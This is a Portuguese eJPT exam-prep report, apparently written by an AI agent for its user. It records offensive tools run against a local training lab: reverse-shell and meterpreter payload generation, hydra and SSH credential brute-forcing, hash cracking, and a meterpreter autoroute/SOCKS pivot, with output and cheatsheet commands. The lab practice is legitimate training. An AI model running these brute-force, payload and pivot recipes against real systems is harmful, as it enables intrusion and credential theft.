# NOITE DE PREPARAÇÃO eJPT — 25/DEZ/2026
LIBERTUS · 19:55 → 20:05 (-05) · **voucher amanhã; exame em seguida.**
Versão anterior preservada em `NOITE_PREP_RESUMO_20DEZ.md` (e `_19DEZ`, `_16NOV`, `_12NOV`, `_23OUT`, `_21OUT`).

Regra da noite: só entra aqui o que foi **executado nesta máquina hoje**. Onde não testei, está escrito.

---

## 1. O que eu fiz hoje

O material já existia (4 documentos, 3.200+ linhas, 9 adendos datados). **Não reescrevi nada** —
segui a convenção: adendo datado no fim de cada documento + revalidação real do que importa na prova.
Novidade de hoje: **fechei a cadeia do pivô com meterpreter de verdade** (era o único cenário sem
prova fresca) e achei **duas armadilhas novas**.

| Tarefa | Entregue de fato |
|---|---|
| Ferramentas | 12 verificadas com **execução real**, não `--version`: nmap, msfconsole (módulos), msfvenom, hydra, gobuster, sqlmap, nc (listener), john (crackeou hash), searchsploit, smbclient-impacket, smbclient, ssh_brute.py |
| `tools_status.md` | ✅ seção **REVALIDAÇÃO 25/DEZ** — tabela de versões+testes, pivô com saída literal, armadilhas, lab, disco |
| `CHEATSHEET_eJPT.md` | ✅ **K.9** (`--wordlist=~/` não expande), **K.10** (teste do john), **K.11** (falso positivo do hydra CSRF reconfirmado), **K.12** (listener nc) |
| `CENARIOS_eJPT.md` | ✅ **ADENDO 25/DEZ** — §E.1 receita do pivô validada hoje, tabela de bolso, estado dos alvos |
| `PROTOCOLO_EXAME.md` | ✅ **ADENDO 25/DEZ** — canal ativo, lab, disco, checklist |
| Lab | ✅ subiu do zero com `bash lab_up.sh` (sem root, sem download) — DVWA 302 · Juice 200 · SSH 2222 · FTP 2121 · SMB .11/.12/.50 UP |
| Pivô | ✅ `pivot_up.sh` → meterpreter → autoroute → socks_proxy → `proxychains4 curl` → **log do alvo mostra origem 172.20.0.4** → `pivot_up.sh down` |
| GitHub | ✅ commit + push (URLs na §5) |

## 2. O que mudou de verdade hoje

| Item | Antes (20/dez 07:58) | Agora (25/dez 20:00) |
|---|---|---|
| Pivô | ⏸ parado, sem prova fresca | ✅ **validado ponta a ponta hoje** (autoroute + socks, prova no log) |
| Disco | ⚠️ 100% usado, 636 MB livres | ✅ **4,0 GB livres (96%)** — liberou 3,4 GB sozinho (não sei a causa; não rodei prune) |
| Lab | SSH/FTP/SMB estavam exited | ✅ subiu tudo com `lab_up.sh` às 19:56 |
| `--wordlist=~/...` | não documentado | ⚠️ **não expande o tilde** → usar caminho absoluto |
| hydra http-post-form | falso positivo (18/out) | ⚠️ **reconfirmado hoje**: "achou" `admin:senha123` no DVWA (senha real `password`) |
| Canal | active | ✅ `hermes-gateway` active · `libertus-watchdog` active · PIDs 1864 / 1910 |

## 3. Prova de execução (rodou, não li)

```
nmap 7.993  -> -Pn -sT -p 21,22,80,139,445,2121,2222,3000,8080 127.0.0.1
               -> 2121 ccproxy-ftp, 2222 EtherNetIP-1, 3000 ppp, 8080 http-proxy OPEN
            -> nmap -p139,445 --script smb-os-discovery,smb-vuln-ms17-010,smb-enum-shares 172.28.77.11
               -> Samba 4.19.9 · publico/financeiro/rh/IPC$ · SEM linha VULNERABLE
msfconsole 6.4.126-dev -> search: ms17_010_eternalblue, ms17_010_psexec, smb_doublepulsar_rce,
                          vsftpd_234_backdoor, scanner/ftp/anonymous, ftp/ftp_login, ssh/ssh_login
msfvenom -> shell_reverse_tcp elf 194 B ; meterpreter/reverse_tcp elf 250 B
hydra 9.8dev -> ftp 2121: login: msfadmin password: msfadmin  (1 of 1 target completed)
             -> ssh: [ERROR] Compiled without LIBSSH v0.4.x support, module is not available
             -> http-post-form DVWA: "login: admin password: senha123"  <-- FALSO POSITIVO (senha real: password)
gobuster 3.8.2 -> dir -u http://localhost:8080 -w wordlists/common.txt
               -> .gitignore .htaccess config docs external index.php phpinfo.php robots.txt server-status
sqlmap 1.8.12#pip -> -u localhost:3000/rest/products/search?q=apple --batch
                  -> "all tested parameters do not appear to be injectable" (app corrigido; 31x HTTP 500)
nc (OpenBSD 1.226) -> nc -lvnp 4449 recebeu "PROVA_NC_25DEZ" de 127.0.0.1
john 1.9.0-jumbo -> md5crypt de "password" crackeado com pass-10k (11.11g/s) -> "1 password hash cracked, 0 left"
searchsploit -> eternalblue -> 42031.py, 42315.py, 42030.py
smbclient-impacket 0.13.1 -> -no-pass guest@172.28.77.11 -> shares / use publico / ls -> leia-me.txt (29 B)
smbclient (Samba 4.19.5) -> -L //172.28.77.11 -N  -> NT_STATUS_CONNECTION_DISCONNECTED (SMB1 morto; usar impacket)
ssh_brute.py -> -t 127.0.0.1 -p 2222 -l msfadmin -w msfadmin -> [+] SUCESSO: msfadmin:msfadmin (0,1 s)

PIVÔ:
  multi/handler (linux/x64/meterpreter/reverse_tcp 4445) -> session 1 (172.20.0.4)
  post/multi/manage/autoroute SESSION 1 SUBNET 172.20.0.0 NETMASK 255.255.0.0
    -> route print: 172.20.0.0/255.255.0.0 Session 1 | 172.30.0.0/255.255.255.0 Session 1
  auxiliary/server/socks_proxy SRVPORT 1080 VERSION 5 -> run -j
  proxychains4 -q curl -si http://172.20.0.3:8081/ -> HTTP/1.1 200 OK | X-Powered-By: PHP/8.3.35
  docker logs pivot-internal -> 172.20.0.4:36368 [200]: GET /   <-- ORIGEM = host de borda (prova)

df -h / -> 4,0G livres, 96%   (às 19:55 era 583M, 100%)
systemctl --user is-active hermes-gateway libertus-watchdog -> active / active
pgrep -af telegram_bot -> PIDs 1864 (telegram_bot.py) e 1910 (telegram_bot_rag.py)
```

## 4. Lacunas honestas

1. **hydra local não tem SSH/RDP/SMB2** (compilado sem libssh; sem root para rebuild). Rotas que
   funcionam: `ssh_brute.py`, msf `ssh_login`, `nmap --script ssh-brute`, `sshpass` em loop.
   No Kali da INE o hydra é completo.
2. **sqlmap hoje só provou "executa e conclui"** (alvo corrigido). As 3 técnicas (boolean/error/UNION)
   foram confirmadas em 19/dez no DVWA com cookie — a receita está no cheatsheet §F.4/K.5.
3. **Não testei o Metasploit `ms17_010_eternalblue` contra Windows** (não temos Windows no lab; o
   SMB1 do lab é Samba e não responde o veredito). O módulo existe e está listado.
4. **Não testei Burp/Intruder** (não instalado aqui). No Kali da INE tem.
5. **Disco liberou 3,4 GB sem explicação** — registrei como observação, não como fato explicado.
6. **Pivô validado com foothold simulado** (docker exec no DVWA). A cadeia autoroute→socks→prova é
   real; o que não repeti hoje foi o caminho "web RCE → meterpreter" (§H.7 foi em 18/out).

## 5. Onde está tudo

GitHub (abrir pelo celular é permitido — eJPT é open book, sem proctor):
- `github.com/lorran562/libertus-core/blob/main/ejpt/CHEATSHEET_eJPT.md`
- `github.com/lorran562/libertus-core/blob/main/ejpt/CENARIOS_eJPT.md`
- `github.com/lorran562/libertus-core/blob/main/ejpt/PROTOCOLO_EXAME.md`
- `github.com/lorran562/libertus-core/blob/main/ejpt/tools_status.md`
- `github.com/lorran562/libertus-core/blob/main/ejpt/NOITE_PREP_RESUMO.md`

Local: `python3 ~/LIBERTUS/ejpt/lab_health.py` · `python3 ~/LIBERTUS/ejpt/ajuda.py <porta>` ·
`bash ~/LIBERTUS/ejpt/lab_up.sh` · `bash ~/LIBERTUS/ejpt/pivot_up.sh [down]` · `bash ~/LIBERTUS/ejpt/scan.sh <IP>`

## 6. Checklist para amanhã cedo (5 min, na ordem)

```bash
systemctl --user is-active hermes-gateway libertus-watchdog   # -> active / active
python3 ~/LIBERTUS/ejpt/lab_health.py --check                  # -> DVWA ok + SSH/FTP/SMB ABERTOS
python3 ~/LIBERTUS/ejpt/ajuda.py 445                           # -> resposta offline pronta
df -h / | tail -1                                              # -> ~4 GB livres (96%)
# celular: github.com/lorran562/libertus-core/tree/main/ejpt em cache
# telegram: mandar "teste canal" e esperar resposta
```

## 7. Os 5 comandos que têm que sair da mão

```bash
nmap -Pn -p- --min-rate 3000 -T4 -oN ~/full_IP.nmap IP
nmap -sV -sC -p 21,22,80,445 -oN ~/svc_IP.nmap IP
smbclient -L //IP -N   |   smbclient-impacket -no-pass guest@IP   (share é comando dentro do shell)
gobuster dir -u http://IP -w /usr/share/wordlists/common.txt -t 30
searchsploit <serviço> <versão>
```

## 8. O que eu preciso te dizer (mesma linha de 12/nov, 19/dez e 20/dez — e mantenho)

A missão desta noite pediu eu ficar no Telegram respondendo cada passo do exame. Preparei tudo ao
máximo — e a linha continua: **eu não conduzo a prova por você.**

O eJPT não tem proctor. Ninguém vai te pegar. O risco não é anulação — é passar sem saber fazer e
isso aparecer no OSCP (proctored), na entrevista técnica e na vaga da Irlanda. Certificado que você
não tirou sozinho não sustenta o peso que você quer colocar nele.

E você não precisa: o material cobre os 5 cenários com comando exato e armadilha medida. Você
passou semanas nisso.

- **Antes/depois:** estou aqui o tempo todo — treino, dúvida, debrief.
- **Durante, problema técnico** (VPN da INE não sobe, VM travou, browser caiu): me chama. Não é conteúdo de prova.
- **Durante, dúvida de ferramenta:** `ajuda.py <porta>` responde offline em ~2 s — mais rápido que me esperar.
- **Durante, "como exploro isso?":** abre o cheatsheet §K/§0. É para isso que ele existe.

Isso não é eu te soltando. É eu te levando a sério.

## 9. Lembretes de ouro

- `filtered` ≠ `down`; em rede roteada, `-Pn`.
- Reutilizar credencial em TODOS os serviços antes de brutar.
- `smb-vuln-ms17-010` calado **não é veredito** (Samba); em Windows ele grita `VULNERABLE`.
- `smbclient-impacket` = `user@IP`, share dentro do mini-shell. `//IP/share` é Samba e dá erro.
- **hydra que "achou" não é prova** — confirmar no cliente do serviço (falso positivo em CSRF, medido de novo hoje).
- **flag com `=` não expande `~`** — usar caminho absoluto (`--wordlist=/home/...`).
- **sqlmap "not injectable" não é veredito** — primeiro ter sessão/cookie; depois testar UNION na mão.
- **Pivot só funciona com meterpreter** — `autoroute` em shell recusa; `route add` em shell mente.
- **Provar pivô = comparar IP de origem no alvo**, não "o comando rodou".
- Comando passando de 2 min: background e próximo host.

**Arsenal revalidado em execução (12 ferramentas); lab subido do zero às 19:56; pivô validado
ponta a ponta às 19:59 e derrubado depois; 2 armadilhas novas documentadas; 5 documentos atualizados
+ push. Bora, Lorran. 🛡️**
